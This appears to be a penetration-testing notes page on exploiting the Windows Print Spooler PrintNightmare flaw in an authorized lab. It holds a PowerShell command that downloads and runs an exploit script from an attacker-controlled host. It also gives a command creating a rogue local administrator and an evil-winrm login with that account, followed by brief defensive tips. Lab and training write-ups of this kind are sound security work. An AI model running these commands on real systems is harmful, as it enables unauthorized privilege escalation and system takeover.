---
description: Validate Windows Print Spooler exploitation conditions and test PrintNightmare in an authorized lab.
icon: print
hidden: true
noIndex: true
noRobotsIndex: true
tags:
  - printnightmare
  - cve-2021-1675
  - windows-spooler
  - windows-service-exploitation
layout:
  tags:
    visible: false
---

# Print Spooler - PrintNightmare

`spoolsv.exe` is the Windows Print Spooler service. When a target is vulnerable, PrintNightmare-style exploitation may allow local or remote privilege escalation depending on the Windows version, patch level, and service exposure.

## Detection

Correlate an active or exposed Print Spooler service with the exact Windows version and installed patches.

<figure><img src="../../.gitbook/assets/image (1182).png" alt="Windows Print Spooler service identified"><figcaption></figcaption></figure>

## Lab Exploit

{% embed url="https://github.com/calebstewart/CVE-2021-1675" %}

<figure><img src="../../.gitbook/assets/image (1184).png" alt="PrintNightmare exploit repository"><figcaption></figcaption></figure>

Load the script:

```powershell
IEX(New-Object Net.WebClient).downloadString('http://10.10.14.7/CVE-2021-1675.ps1')
```

Create a local administrator user in the lab:

```powershell
Invoke-Nightmare -DriverName "Xerox" -NewUser "jordan" -NewPassword "jordan1234!$"
```

<figure><img src="../../.gitbook/assets/image (1185).png" alt="Invoke-Nightmare creating a local administrator user"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1187).png" alt="New administrative user validation"><figcaption></figcaption></figure>

## Connect

```powershell
evil-winrm -i 10.10.11.106 -u 'jordan' -p 'jordan1234!$'
```

<figure><img src="../../.gitbook/assets/image (1186).png" alt="Evil-WinRM connection with the created administrator account"><figcaption></figcaption></figure>

## Key Points

* Confirm vulnerability through version and patch validation.
* Disable the Print Spooler where it is not required, especially on sensitive servers.
* Monitor sudden local administrator account creation and suspicious printer driver operations.
